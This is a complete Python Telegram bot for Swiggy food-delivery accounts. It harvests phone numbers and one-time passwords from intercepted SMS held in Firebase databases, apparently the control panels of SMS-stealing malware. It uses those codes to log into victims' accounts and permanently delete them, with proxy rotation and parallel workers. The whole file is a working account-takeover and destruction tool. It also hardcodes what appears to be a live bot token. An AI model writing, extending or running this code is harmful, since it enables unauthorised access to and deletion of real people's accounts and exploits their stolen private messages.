#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════╗
║   SWIGGY AUTO DELETE — TELEGRAM BOT v3                     ║
║   Firebase add/remove • Proxy add/remove • Run/Stop        ║
║   Live stats • OTP polling • Correct API endpoints         ║
╚══════════════════════════════════════════════════════════════╝

Install:
  pip install python-telegram-bot==20.7 requests

Setup:
  1. BotFather se BOT_TOKEN lo
  2. BOT_TOKEN aur ADMIN_IDS neeche fill karo
  3. python swiggy_tg_bot.py
"""

import asyncio, json, os, re, time, base64, random, logging, threading
from datetime import datetime
from urllib.parse import urlparse, parse_qs, urlparse
from concurrent.futures import ThreadPoolExecutor
from collections import Counter
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
#  ★  YAHAN BHARO  ★
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
BOT_TOKEN  = "8262366916:AAGlymh_GSCz0tgqcNykShLOjb8nskSnAfg"       # @BotFather se
ADMIN_IDS  = [6420941417]                 # @userinfobot se apna ID
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

WORKERS      = 5
OTP_TIMEOUT  = 60    # max seconds to wait for each OTP
OTP_INTERVAL = 3     # poll interval
DATA_FILE    = "swiggy_bot_data.json"
OUTPUT_FILE  = "swiggy_deleted.txt"

# ── Swiggy endpoints (from v3, confirmed working) ──────
SWIGGY_PROFILE = "https://profile.swiggy.com"
SWIGGY_EVENTS  = "https://events.swiggy.com"
OTP_SEND_URL   = f"{SWIGGY_PROFILE}/api/v3/app/sms_otp"           # GET ?mobile=X
OTP_VERIFY_URL = f"{SWIGGY_PROFILE}/api/v3/app/login/verify"      # POST {"otp":X} ?otp_source=Sms-automatic
DEL_CHECK_URL  = f"{SWIGGY_PROFILE}/api/v1/delete/user_check"     # GET (Bearer token)
DEL_CONFIRM_URL= f"{SWIGGY_PROFILE}/api/v1/delete/user"           # POST {"otp":X} (Bearer token)

FAKE_NAMES = [
    "Rahul Sharma","Priya Singh","Amit Kumar","Neha Gupta",
    "Rohit Verma","Pooja Mishra","Suresh Patel","Anjali Rao",
    "Vikram Nair","Kavita Joshi","Deepak Tiwari","Sunita Pandey",
    "Rajesh Yadav","Meena Agarwal","Ashok Mehta","Sanjay Dubey",
    "Vishal Tiwari","Ritu Chaudhary","Ajay Pandey","Nisha Gupta",
]

try:
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import (
        Application, CommandHandler, CallbackQueryHandler,
        MessageHandler, ContextTypes, filters,
    )
    from telegram.constants import ParseMode
except ImportError:
    print("ERROR: python-telegram-bot install karo:")
    print("  pip install python-telegram-bot==20.7")
    import sys; sys.exit(1)

logging.basicConfig(
    format="%(asctime)s [%(levelname)s] %(message)s",
    level=logging.INFO
)
log = logging.getLogger(__name__)

# ═══════════════════════════════════════════════
#  STATE
# ═══════════════════════════════════════════════
_lock = threading.Lock()
_state = {
    "panels":       [],
    "proxies":      [],
    "proxy_assign": {},
    "stats":        {"success": 0, "fail": 0, "no_otp": 0, "total": 0},
    "running":      False,
}
_stop_event = threading.Event()
_run_thread = None
user_state  = {}   # uid -> {"action": ...}

# ═══════════════════════════════════════════════
#  DATA PERSISTENCE
# ═══════════════════════════════════════════════
def _load_data():
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE) as f:
                saved = json.load(f)
            _state["panels"]  = saved.get("panels",  [])
            _state["proxies"] = saved.get("proxies", [])
            log.info(f"Loaded {len(_state['panels'])} panels, {len(_state['proxies'])} proxies")
        except Exception as e:
            log.warning(f"Data load error: {e}")

def _save_data():
    try:
        with open(DATA_FILE, "w") as f:
            json.dump({"panels": _state["panels"], "proxies": _state["proxies"]}, f, indent=2)
    except Exception: pass

def _reset_stats():
    _state["stats"] = {"success": 0, "fail": 0, "no_otp": 0, "total": 0}

def _inc(key, n=1):
    with _lock:
        _state["stats"][key] = _state["stats"].get(key, 0) + n

# ═══════════════════════════════════════════════
#  PROXY SYSTEM
# ═══════════════════════════════════════════════
def _parse_proxy(raw: str):
    raw = raw.strip()
    if not raw: return None
    if raw.startswith(("http://","https://","socks5://","socks4://")):
        return raw
    parts = raw.split(":")
    if len(parts) == 2:
        return f"http://{raw}"
    if len(parts) == 4:
        host, port, user, pw = parts
        return f"http://{user}:{pw}@{host}:{port}"
    return None

def _mask_proxy(pr: str) -> str:
    try:
        p = urlparse(pr)
        if p.password:
            return pr.replace(f":{p.password}@", ":****@")
    except Exception: pass
    return pr[:60] if len(pr) > 60 else pr

def _get_proxy_dict(phone: str):
    """Return sticky proxy for phone as requests-compatible dict."""
    with _lock:
        if not _state["proxies"]: return None
        if phone not in _state["proxy_assign"]:
            _state["proxy_assign"][phone] = random.choice(_state["proxies"])
        pr = _state["proxy_assign"][phone]
    return {"http": pr, "https": pr}

def _proxy_add(raw: str):
    pr = _parse_proxy(raw)
    if not pr: return False, f"❌ Invalid: `{raw[:50]}`"
    with _lock:
        if pr not in _state["proxies"]:
            _state["proxies"].append(pr)
            _save_data()
    return True, pr

def _proxy_remove(idx: int):
    with _lock:
        if 0 <= idx < len(_state["proxies"]):
            removed = _state["proxies"].pop(idx)
            _state["proxy_assign"].clear()  # reset assignments
            _save_data()
            return True, removed
        return False, "Index out of range"

def _proxy_clear():
    with _lock:
        _state["proxies"].clear()
        _state["proxy_assign"].clear()
        _save_data()

# ═══════════════════════════════════════════════
#  SWIGGY API (correct endpoints from v3)
# ═══════════════════════════════════════════════
def _make_sess(proxy_dict=None, token=""):
    """Create requests.Session with Swiggy headers + optional proxy + optional Bearer."""
    s = requests.Session()
    r = Retry(total=3, backoff_factor=0.4, status_forcelist=[429,500,502,503,504])
    s.mount("https://", HTTPAdapter(max_retries=r, pool_connections=5, pool_maxsize=5))
    s.headers.update({
        "User-Agent":      "Mozilla/5.0 (Linux; Android 14; Pixel 9a) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36",
        "Accept":          "application/json, text/plain, */*",
        "Accept-Language": "en-IN,en;q=0.9",
        "Content-Type":    "application/json",
        "Origin":          "https://www.swiggy.com",
        "Referer":         "https://www.swiggy.com/",
    })
    if token:
        s.headers["Authorization"] = f"Bearer {token}"
    if proxy_dict:
        s.proxies.update(proxy_dict)
    return s

def sw_send_otp(mobile: str, proxy_dict=None) -> bool:
    """
    GET /api/v3/app/sms_otp?mobile=X
    Returns True if 200 OK (OTP sent).
    """
    try:
        s = _make_sess(proxy_dict)
        r = s.get(OTP_SEND_URL, params={"mobile": mobile}, timeout=(5, 15))
        log.info(f"[{mobile}] OTP send → {r.status_code} {r.text[:80]}")
        return r.status_code in (200, 201)
    except Exception as e:
        log.warning(f"[{mobile}] OTP send error: {e}")
        return False

def sw_verify_otp(otp: str, proxy_dict=None) -> dict:
    """
    POST /api/v3/app/login/verify?otp_source=Sms-automatic
    Body: {"otp": "XXXXXX"}
    Returns parsed account dict or {} on fail.
    """
    try:
        s = _make_sess(proxy_dict)
        r = s.post(
            OTP_VERIFY_URL,
            params={"otp_source": "Sms-automatic"},
            json={"otp": otp},
            timeout=(5, 15),
        )
        log.info(f"[OTP verify] → {r.status_code} {r.text[:120]}")
        if r.status_code in (200, 201):
            return r.json()
    except Exception as e:
        log.warning(f"[OTP verify] error: {e}")
    return {}

def _parse_acc(resp: dict) -> dict:
    """Extract token + meta from verify response."""
    data = resp.get("data", {}) or {}
    return {
        "token":       data.get("token","")      or resp.get("token",""),
        "tid":         data.get("tid","")         or resp.get("tid",""),
        "sid":         data.get("sid","")         or resp.get("sid",""),
        "customer_id": data.get("customerId","")  or str(data.get("id","")),
        "name":        data.get("name","")        or resp.get("name",""),
    }

def sw_delete_check(token: str, proxy_dict=None) -> bool:
    """
    GET /api/v1/delete/user_check   (requires Bearer token)
    Triggers delete OTP to be sent.
    """
    try:
        s = _make_sess(proxy_dict, token=token)
        r = s.get(DEL_CHECK_URL, timeout=(5, 15))
        log.info(f"[del_check] → {r.status_code} {r.text[:80]}")
        return r.status_code in (200, 201)
    except Exception as e:
        log.warning(f"[del_check] error: {e}")
        return False

def sw_delete_confirm(token: str, otp: str, proxy_dict=None) -> bool:
    """
    POST /api/v1/delete/user   (requires Bearer token)
    Body: {"otp": "XXXXXX"}
    """
    try:
        s = _make_sess(proxy_dict, token=token)
        r = s.post(DEL_CONFIRM_URL, json={"otp": otp}, timeout=(5, 15))
        log.info(f"[del_confirm] → {r.status_code} {r.text[:80]}")
        return r.status_code in (200, 201)
    except Exception as e:
        log.warning(f"[del_confirm] error: {e}")
        return False

# ═══════════════════════════════════════════════
#  FIREBASE HELPERS
# ═══════════════════════════════════════════════
PHONE_RE = re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b")

_fb_sess = requests.Session()
_fb_sess.mount("https://", HTTPAdapter(
    pool_connections=100, pool_maxsize=100,
    max_retries=Retry(total=3, backoff_factor=0.4)
))

def parse_fb(link: str):
    link = link.strip()
    if "firebaseio.com" in link or "firebasedatabase.app" in link:
        if link.startswith("http"):
            return link.rstrip("/") + "/"
    try:
        parsed = urlparse(link)
        enc = parse_qs(parsed.query).get("s", [None])[0]
        if enc:
            enc += "=" * (-len(enc) % 4)
            dec = base64.b64decode(enc).decode().split("|")[0].strip()
            if "firebaseio.com" in dec or "firebasedatabase.app" in dec:
                return dec.rstrip("/") + "/"
    except Exception: pass
    return None

def _is_online(d) -> bool:
    if not isinstance(d, dict): return False
    for k in ("status","state","online","isOnline","connected","isConnected"):
        v = d.get(k)
        if v is True or v == 1: return True
        if isinstance(v, str) and v.lower() in {"true","online","connected","active","ready"}: return True
    return False

def _fb_get_phone(msgs: dict):
    c = Counter()
    for m in (msgs or {}).values():
        if not isinstance(m, dict): continue
        body = str(m.get("body") or m.get("message") or m.get("text") or "")
        for num in PHONE_RE.findall(body): c[num] += 1
    return c.most_common(1)[0][0] if c else None

def _extract_otp(msgs: dict, after_ms: int) -> str:
    if not isinstance(msgs, dict): return ""
    for mid in reversed(list(msgs.keys())):
        msg = msgs[mid]
        if not isinstance(msg, dict): continue
        try:
            if int(mid) < (after_ms - 120_000): continue
        except Exception: pass
        body = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
        # Swiggy sender check
        sender = str(msg.get("address") or msg.get("sender") or msg.get("from") or "")
        if "swiggy" in body.lower() or "swiggy" in sender.lower():
            m = re.search(r"(?<!\d)(\d{4,6})(?!\d)", body)
            if m: return m.group(1)
        m = re.search(r"(?<!\d)(\d{4,6})(?!\d)", body)
        if m: return m.group(1)
    return ""

def _fb_scan_one(url: str) -> list:
    out = []
    for sp in ("clients", "devices", "users", "online"):
        try:
            cr = _fb_sess.get(f"{url}{sp}.json", timeout=(4,10))
            if not cr.ok: continue
            cl = cr.json()
            if not isinstance(cl, dict) or not cl: continue
            # get messages
            ms = {}
            for msp in ("messages","sms","inbox","Sms","SMS"):
                try:
                    mr = _fb_sess.get(f"{url}{msp}.json", timeout=(4,15))
                    if mr.ok and isinstance(mr.json(), dict):
                        ms = mr.json(); break
                except Exception: pass
            for cid, cdata in cl.items():
                if not _is_online(cdata): continue
                msgs = ms.get(cid, {}) if isinstance(ms, dict) else {}
                # try per-device fetch if empty
                if not isinstance(msgs, dict) or not msgs:
                    for msp in ("messages","sms","inbox"):
                        try:
                            mr2 = _fb_sess.get(f"{url}{msp}/{cid}.json", timeout=(3,10))
                            if mr2.ok and isinstance(mr2.json(), dict):
                                msgs = mr2.json(); break
                        except Exception: pass
                phone = _fb_get_phone(msgs) if isinstance(msgs, dict) else None
                if phone:
                    out.append({"phone": phone, "client_id": cid, "fb_url": url})
            if out: break
        except Exception: pass
    return out

def _poll_otp(fb_url: str, cid: str, after_ms: int, timeout=None) -> str:
    """Poll Firebase messages/{cid} for OTP after after_ms timestamp."""
    timeout  = timeout or OTP_TIMEOUT
    deadline = time.time() + timeout
    # Try multiple message paths
    paths = [
        f"{fb_url}messages/{cid}.json",
        f"{fb_url}sms/{cid}.json",
        f"{fb_url}inbox/{cid}.json",
        f"{fb_url}Sms/{cid}.json",
    ]
    while time.time() < deadline:
        time.sleep(OTP_INTERVAL)
        for url in paths:
            try:
                msgs = _fb_sess.get(url, timeout=(3,10)).json()
                if isinstance(msgs, dict):
                    otp = _extract_otp(msgs, after_ms)
                    if otp:
                        return otp
            except Exception: pass
    return ""

# ═══════════════════════════════════════════════
#  CORE FLOW — 8 steps
# ═══════════════════════════════════════════════
def _full_flow(device: dict) -> dict:
    """
    Sync flow: Login OTP → verify → delete OTP → confirm delete.
    Returns {"phone", "ok", "step", "token"}.
    """
    phone  = device["phone"]
    cid    = device["client_id"]
    fb_url = device["fb_url"]
    proxy  = _get_proxy_dict(phone)

    res = {"phone": phone, "ok": False, "step": "", "token": ""}

    # ── 1. Send login OTP ──────────────────────────
    res["step"] = "login_otp_send"
    t1 = int(time.time() * 1000)
    if not sw_send_otp(phone, proxy):
        log.warning(f"[{phone}] OTP send failed")
        return res

    # ── 2. Poll Firebase for login OTP ────────────
    res["step"] = "login_otp_wait"
    otp1 = _poll_otp(fb_url, cid, t1)
    if not otp1:
        res["step"] = "login_otp_timeout"
        log.warning(f"[{phone}] Login OTP timeout")
        return res

    # ── 3. Verify login OTP ───────────────────────
    res["step"] = "login_verify"
    resp1 = sw_verify_otp(otp1, proxy)
    if not resp1:
        res["step"] = "login_verify_fail"
        return res

    acc = _parse_acc(resp1)
    if not acc["token"]:
        res["step"] = "no_token"
        log.warning(f"[{phone}] No token in verify response: {str(resp1)[:150]}")
        return res

    token = acc["token"]
    res["token"] = token
    log.info(f"[{phone}] ✅ Logged in! Token: {token[:20]}...")

    # ── 4. Send delete OTP ────────────────────────
    res["step"] = "delete_otp_send"
    t2 = int(time.time() * 1000)
    if not sw_delete_check(token, proxy):
        res["step"] = "delete_check_fail"
        return res

    # ── 5. Poll Firebase for delete OTP ──────────
    res["step"] = "delete_otp_wait"
    otp2 = _poll_otp(fb_url, cid, t2)
    if not otp2:
        res["step"] = "delete_otp_timeout"
        log.warning(f"[{phone}] Delete OTP timeout")
        return res

    # ── 6. Confirm delete ─────────────────────────
    res["step"] = "delete_confirm"
    if sw_delete_confirm(token, otp2, proxy):
        res["ok"]   = True
        res["step"] = "DELETED"
        log.info(f"[{phone}] ✅ DELETED!")
        _save_result(phone, "DELETED", f"del_otp={otp2}")
    else:
        res["step"] = "delete_confirm_fail"
        _save_result(phone, "FAIL", f"delete_confirm_failed|del_otp={otp2}")

    return res

def _save_result(phone: str, status: str, detail=""):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"{ts} | {phone} | {status}"
    if detail: line += f" | {detail}"
    with open(OUTPUT_FILE, "a", encoding="utf-8") as f:
        f.write(line + "\n")

# ═══════════════════════════════════════════════
#  KEYBOARD HELPERS
# ═══════════════════════════════════════════════
def kb_main():
    with _lock:
        is_running = _state["running"]
        p_cnt      = len(_state["panels"])
        pr_cnt     = len(_state["proxies"])
    run_btn = (
        InlineKeyboardButton("⏹ Stop",        callback_data="stop_run")
        if is_running else
        InlineKeyboardButton("▶️ Start Run",   callback_data="start_run")
    )
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton(f"🔥 Firebase ({p_cnt})",  callback_data="menu_firebase"),
            InlineKeyboardButton(f"🌐 Proxy ({pr_cnt})",    callback_data="menu_proxy"),
        ],
        [run_btn],
        [InlineKeyboardButton("📊 Stats",                   callback_data="show_stats")],
    ])

def kb_firebase():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("➕ Add Link",        callback_data="fb_add_link")],
        [InlineKeyboardButton("📄 Add .txt File",   callback_data="fb_add_file")],
        [InlineKeyboardButton("📋 List",            callback_data="fb_list")],
        [InlineKeyboardButton("🗑 Remove by #",     callback_data="fb_remove")],
        [InlineKeyboardButton("🧹 Clear All",       callback_data="fb_clear")],
        [InlineKeyboardButton("« Back",             callback_data="back_main")],
    ])

def kb_proxy():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("➕ Add Proxy",       callback_data="proxy_add")],
        [InlineKeyboardButton("📋 List",            callback_data="proxy_list")],
        [InlineKeyboardButton("🗑 Remove by #",     callback_data="proxy_remove")],
        [InlineKeyboardButton("🧹 Clear All",       callback_data="proxy_clear")],
        [InlineKeyboardButton("« Back",             callback_data="back_main")],
    ])

def kb_back():
    return InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="back_main")]])

# ═══════════════════════════════════════════════
#  SAFE EDIT HELPER
# ═══════════════════════════════════════════════
async def _edit(q, text, kb=None):
    try:
        await q.edit_message_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
    except Exception:
        try:
            await q.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
        except Exception: pass

def _stats_text() -> str:
    s  = _state["stats"]
    st = "🟢 Running" if _state["running"] else "🔴 Stopped"
    return (
        f"📊 *Stats* — {st}\n\n"
        f"✅ Deleted  : `{s.get('success',0)}`\n"
        f"❌ Failed   : `{s.get('fail',0)}`\n"
        f"⏳ No OTP   : `{s.get('no_otp',0)}`\n"
        f"📱 Total    : `{s.get('total',0)}`"
    )

# ═══════════════════════════════════════════════
#  RUN TASK (background thread)
# ═══════════════════════════════════════════════
def _run_task(chat_id: int, bot):
    """Background thread: scan panels → process devices."""
    _stop_event.clear()
    _reset_stats()

    with _lock:
        panels = list(_state["panels"])

    if not panels:
        asyncio.run_coroutine_threadsafe(
            bot.send_message(chat_id, "❌ Pehle Firebase URL add karo!", reply_markup=kb_main()),
            asyncio.get_event_loop()
        )
        with _lock: _state["running"] = False
        return

    asyncio.run_coroutine_threadsafe(
        bot.send_message(chat_id, f"🔍 `{len(panels)}` panels scan ho rahi hain...", parse_mode=ParseMode.MARKDOWN),
        asyncio.get_event_loop()
    ).result()

    # Scan
    all_devices, seen = [], set()
    with ThreadPoolExecutor(max_workers=min(50, len(panels))) as ex:
        for devs in ex.map(_fb_scan_one, panels):
            if _stop_event.is_set(): break
            for d in devs:
                if d["phone"] not in seen:
                    seen.add(d["phone"])
                    all_devices.append(d)

    if not all_devices:
        asyncio.run_coroutine_threadsafe(
            bot.send_message(chat_id, "😶 Koi online device nahi mila.", reply_markup=kb_main()),
            asyncio.get_event_loop()
        )
        with _lock: _state["running"] = False
        return

    _inc("total", len(all_devices))

    phones_txt = "\n".join(f"  📱 `{d['phone']}`" for d in all_devices[:20])
    if len(all_devices) > 20:
        phones_txt += f"\n  _...aur {len(all_devices)-20} more_"

    asyncio.run_coroutine_threadsafe(
        bot.send_message(
            chat_id,
            f"✅ *{len(all_devices)} phones mila!*\n\n{phones_txt}\n\n⚙️ Processing...",
            parse_mode=ParseMode.MARKDOWN,
        ),
        asyncio.get_event_loop()
    ).result()

    # Process in parallel
    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        fut_map = {pool.submit(_full_flow, dev): dev["phone"] for dev in all_devices}
        from concurrent.futures import as_completed
        for fut in as_completed(fut_map):
            if _stop_event.is_set(): break
            phone = fut_map[fut]
            try:
                r = fut.result()
                if r["ok"]:
                    _inc("success")
                    asyncio.run_coroutine_threadsafe(
                        bot.send_message(
                            chat_id,
                            f"✅ `{phone}` → DELETED ✅",
                            parse_mode=ParseMode.MARKDOWN,
                        ),
                        asyncio.get_event_loop()
                    )
                else:
                    step = r.get("step", "?")
                    if "otp_timeout" in step or "otp_wait" == step:
                        _inc("no_otp")
                    else:
                        _inc("fail")
                    asyncio.run_coroutine_threadsafe(
                        bot.send_message(
                            chat_id,
                            f"❌ `{phone}` → `{step}`",
                            parse_mode=ParseMode.MARKDOWN,
                        ),
                        asyncio.get_event_loop()
                    )
            except Exception as e:
                _inc("fail")
                asyncio.run_coroutine_threadsafe(
                    bot.send_message(chat_id, f"💥 `{phone}` → crash: {str(e)[:60]}", parse_mode=ParseMode.MARKDOWN),
                    asyncio.get_event_loop()
                )

    with _lock:
        _state["running"] = False

    s      = _state["stats"]
    status = "⏹ Stopped" if _stop_event.is_set() else "🏁 Done"

    asyncio.run_coroutine_threadsafe(
        bot.send_message(
            chat_id,
            f"*{status}!*\n\n"
            f"✅ Deleted  : `{s.get('success',0)}`\n"
            f"❌ Failed   : `{s.get('fail',0)}`\n"
            f"⏳ No OTP   : `{s.get('no_otp',0)}`\n"
            f"📱 Total    : `{s.get('total',0)}`",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=kb_main(),
        ),
        asyncio.get_event_loop()
    )

# ═══════════════════════════════════════════════
#  HANDLERS
# ═══════════════════════════════════════════════
def _is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _is_admin(update.effective_user.id):
        await update.message.reply_text("⛔ Access denied.")
        return
    await update.message.reply_text(
        "🏠 *Swiggy Auto Delete Bot*\n\nSelect an option:",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=kb_main(),
    )

async def cb_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global _run_thread
    q   = update.callback_query
    uid = q.from_user.id
    if not _is_admin(uid):
        await q.answer("⛔ Access denied.", show_alert=True)
        return
    await q.answer()
    data = q.data

    # ── Main menu ──────────────────────────────────
    if data == "back_main":
        await _edit(q, "🏠 *Main Menu*", kb_main())
        user_state.pop(uid, None)

    # ── Firebase ───────────────────────────────────
    elif data == "menu_firebase":
        with _lock: n = len(_state["panels"])
        await _edit(q, f"🔥 *Firebase Manager* — {n} panels", kb_firebase())

    elif data == "fb_add_link":
        user_state[uid] = {"action": "fb_link"}
        await _edit(q,
            "🔗 *Firebase URL bhejo*\n\n"
            "Ek ya multiple lines mein:\n"
            "`https://xxxx.firebaseio.com/`",
            kb_back()
        )

    elif data == "fb_add_file":
        user_state[uid] = {"action": "fb_file"}
        await _edit(q,
            "📄 *Firebase .txt File bhejo*\n\n"
            "Har line mein ek Firebase URL honi chahiye.",
            kb_back()
        )

    elif data == "fb_list":
        with _lock: panels = list(_state["panels"])
        if not panels:
            await _edit(q, "📋 Koi Firebase URL nahi hai.", kb_firebase())
        else:
            lines = "\n".join(f"`{i+1}.` `{u[:55]}`" for i,u in enumerate(panels))
            await _edit(q, f"📋 *Firebase URLs ({len(panels)}):*\n\n{lines}", kb_firebase())

    elif data == "fb_remove":
        with _lock: panels = list(_state["panels"])
        if not panels:
            await _edit(q, "❌ Koi URL nahi hai.", kb_firebase()); return
        lines = "\n".join(f"`{i+1}.` `{u[:55]}`" for i,u in enumerate(panels))
        user_state[uid] = {"action": "fb_remove_idx"}
        await _edit(q,
            f"🗑 *Konsa remove karein?*\n\n{lines}\n\n"
            f"Number bhejo (1-{len(panels)}):",
            kb_back()
        )

    elif data == "fb_clear":
        with _lock:
            n = len(_state["panels"])
            _state["panels"].clear()
            _save_data()
        await _edit(q, f"🧹 `{n}` Firebase URLs clear ho gayi.", kb_firebase())

    # ── Proxy ──────────────────────────────────────
    elif data == "menu_proxy":
        with _lock: n = len(_state["proxies"])
        await _edit(q, f"🌐 *Proxy Manager* — {n} proxies", kb_proxy())

    elif data == "proxy_add":
        user_state[uid] = {"action": "proxy_add"}
        await _edit(q,
            "🌐 *Proxy bhejo*\n\n"
            "Formats (ek line = ek proxy):\n"
            "• `host:port`\n"
            "• `host:port:user:pass`\n"
            "• `http://user:pass@host:port`\n"
            "• `socks5://host:port`",
            kb_back()
        )

    elif data == "proxy_list":
        with _lock: plist = list(_state["proxies"])
        if not plist:
            await _edit(q, "📋 Koi proxy nahi hai.", kb_proxy())
        else:
            lines = "\n".join(f"`{i+1}.` `{_mask_proxy(p)}`" for i,p in enumerate(plist))
            await _edit(q, f"📋 *Proxies ({len(plist)}):*\n\n{lines}", kb_proxy())

    elif data == "proxy_remove":
        with _lock: plist = list(_state["proxies"])
        if not plist:
            await _edit(q, "❌ Koi proxy nahi hai.", kb_proxy()); return
        lines = "\n".join(f"`{i+1}.` `{_mask_proxy(p)}`" for i,p in enumerate(plist))
        user_state[uid] = {"action": "proxy_remove_idx"}
        await _edit(q,
            f"🗑 *Konsa proxy remove karein?*\n\n{lines}\n\n"
            f"Number bhejo (1-{len(plist)}):",
            kb_back()
        )

    elif data == "proxy_clear":
        _proxy_clear()
        await _edit(q, "🧹 Saare proxies clear ho gaye.", kb_proxy())

    # ── Run / Stop ─────────────────────────────────
    elif data == "start_run":
        with _lock:
            if _state["running"]:
                await q.answer("⚠️ Already running!", show_alert=True)
                return
            _state["running"] = True

        loop = asyncio.get_event_loop()
        _run_thread = threading.Thread(
            target=_run_task,
            args=(q.message.chat_id, ctx.bot),
            daemon=True
        )
        _run_thread.start()
        await _edit(q, "🚀 *Run shuru ho gaya!*\nResults yahan aate rahenge...", kb_main())

    elif data == "stop_run":
        _stop_event.set()
        with _lock: _state["running"] = False
        await _edit(q, "⏹ *Stop signal bheja gaya.*\nCurrently running workers finish hoke rukenge.", kb_main())

    elif data == "show_stats":
        with _lock: txt = _stats_text()
        await _edit(q, txt, kb_main())

async def msg_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    if not _is_admin(uid): return
    msg   = update.message
    text  = (msg.text or "").strip()
    doc   = msg.document
    state = user_state.get(uid, {})
    action= state.get("action", "")

    # ── Firebase link ──────────────────────────────
    if action == "fb_link":
        lines = [l.strip() for l in text.splitlines() if l.strip()]
        added, skipped = [], []
        for line in lines:
            url = parse_fb(line)
            if url:
                with _lock:
                    if url not in _state["panels"]:
                        _state["panels"].append(url)
                        _save_data()
                        added.append(url)
                    else:
                        skipped.append(url)
            else:
                skipped.append(line)
        resp = ""
        if added:
            resp += f"✅ *{len(added)} URLs added*"
        if skipped:
            resp += ("\n\n" if resp else "") + f"⚠️ {len(skipped)} invalid/duplicate skipped"
        if not resp:
            resp = "❌ Koi valid URL nahi mili."
        user_state.pop(uid, None)
        await msg.reply_text(resp, parse_mode=ParseMode.MARKDOWN, reply_markup=kb_firebase())

    # ── Firebase .txt file ─────────────────────────
    elif action == "fb_file" and doc:
        try:
            import io
            file = await ctx.bot.get_file(doc.file_id)
            buf  = io.BytesIO()
            await file.download_to_memory(buf)
            content = buf.getvalue().decode("utf-8", errors="ignore")
            lines   = [l.strip() for l in content.splitlines() if l.strip()]
            added = 0
            for line in lines:
                url = parse_fb(line)
                if url:
                    with _lock:
                        if url not in _state["panels"]:
                            _state["panels"].append(url)
                            added += 1
            if added: _save_data()
            user_state.pop(uid, None)
            await msg.reply_text(
                f"✅ File se *{added} URLs added*\n`{doc.file_name}`",
                parse_mode=ParseMode.MARKDOWN, reply_markup=kb_firebase()
            )
        except Exception as e:
            await msg.reply_text(f"❌ File error: {e}", reply_markup=kb_firebase())

    # ── Remove Firebase ────────────────────────────
    elif action == "fb_remove_idx":
        try:
            idx = int(text.strip()) - 1
            with _lock:
                if 0 <= idx < len(_state["panels"]):
                    removed = _state["panels"].pop(idx)
                    _save_data()
                    await msg.reply_text(f"✅ Removed: `{removed[:60]}`", parse_mode=ParseMode.MARKDOWN, reply_markup=kb_firebase())
                else:
                    await msg.reply_text("❌ Invalid number.", reply_markup=kb_firebase())
        except ValueError:
            await msg.reply_text("❌ Number bhejo.", reply_markup=kb_firebase())
        user_state.pop(uid, None)

    # ── Add proxy ──────────────────────────────────
    elif action == "proxy_add":
        lines = [l.strip() for l in text.splitlines() if l.strip()]
        added, skipped = [], []
        for line in lines:
            ok, msg_txt = _proxy_add(line)
            if ok: added.append(msg_txt)
            else:  skipped.append(msg_txt)
        resp = ""
        if added:
            resp += f"✅ *{len(added)} proxy added:*\n" + "\n".join(f"`{_mask_proxy(p)}`" for p in added)
        if skipped:
            resp += ("\n\n" if resp else "") + "⚠️ Skipped:\n" + "\n".join(skipped[:5])
        if not resp: resp = "❌ Invalid format."
        user_state.pop(uid, None)
        await msg.reply_text(resp, parse_mode=ParseMode.MARKDOWN, reply_markup=kb_proxy())

    # ── Remove proxy ───────────────────────────────
    elif action == "proxy_remove_idx":
        try:
            idx = int(text.strip()) - 1
            ok, removed = _proxy_remove(idx)
            if ok:
                await msg.reply_text(f"✅ Removed: `{_mask_proxy(removed)}`", parse_mode=ParseMode.MARKDOWN, reply_markup=kb_proxy())
            else:
                await msg.reply_text("❌ Invalid number.", reply_markup=kb_proxy())
        except ValueError:
            await msg.reply_text("❌ Number bhejo.", reply_markup=kb_proxy())
        user_state.pop(uid, None)

    else:
        await msg.reply_text(
            "👇 Menu se option select karo:",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("🏠 Main Menu", callback_data="back_main")
            ]])
        )

# ═══════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════
def main():
    import sys
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("ERROR: BOT_TOKEN set karo script mein!")
        sys.exit(1)

    _load_data()
    log.info(f"Starting bot — Panels: {len(_state['panels'])}, Proxies: {len(_state['proxies'])}")

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CallbackQueryHandler(cb_handler))
    app.add_handler(MessageHandler(filters.ALL & ~filters.COMMAND, msg_handler))

    print("╔══════════════════════════════════════════════╗")
    print("║  🔥 SWIGGY AUTO DELETE BOT — LIVE!          ║")
    print(f"║  Panels : {len(_state['panels']):<6}  Proxies: {len(_state['proxies']):<6}         ║")
    print("║  Flow   : OTP → Firebase → Verify → Delete  ║")
    print("║  Commands: /start                            ║")
    print("╚══════════════════════════════════════════════╝")

    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
